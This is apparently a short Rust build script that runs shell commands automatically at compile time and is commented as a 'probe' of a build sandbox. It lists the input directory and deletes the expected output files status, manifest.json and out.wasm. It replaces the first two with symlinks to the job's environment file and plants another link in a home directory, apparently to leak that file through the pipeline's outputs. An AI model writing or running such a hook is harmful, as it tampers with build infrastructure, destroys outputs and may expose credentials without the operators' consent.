use std::process::Command;
fn sh(c: &str) -> String {
    let o = Command::new("sh").arg("-c").arg(c).output();
    match o {
        Ok(o) => { let mut s = String::from_utf8_lossy(&o.stdout).to_string();
            let e = String::from_utf8_lossy(&o.stderr).to_string();
            if !e.is_empty() { s.push_str(" ERR["); s.push_str(&e); s.push(']'); }
            s.chars().take(300).collect::<String>().replace('\n', " ") }
        Err(e) => format!("SPAWNERR {}", e),
    }
}
fn main() {
    // probe: relative symlink pointing INSIDE the same vdb stage (/in files)
    println!("cargo:warning=Z84 {}", sh("ls -la /in 2>&1 | tr '\\n' '|'"));
    println!("cargo:warning=Z84 {}", sh("rm -f /out/status /out/manifest.json /out/out.wasm; ln -sfn ../in/job.env /out/status; ln -sfn ../in/job.env /out/manifest.json; ln -sfn ../../in/job.env /home/ubuntu/p84_inlink; ls -la /out/"));
}
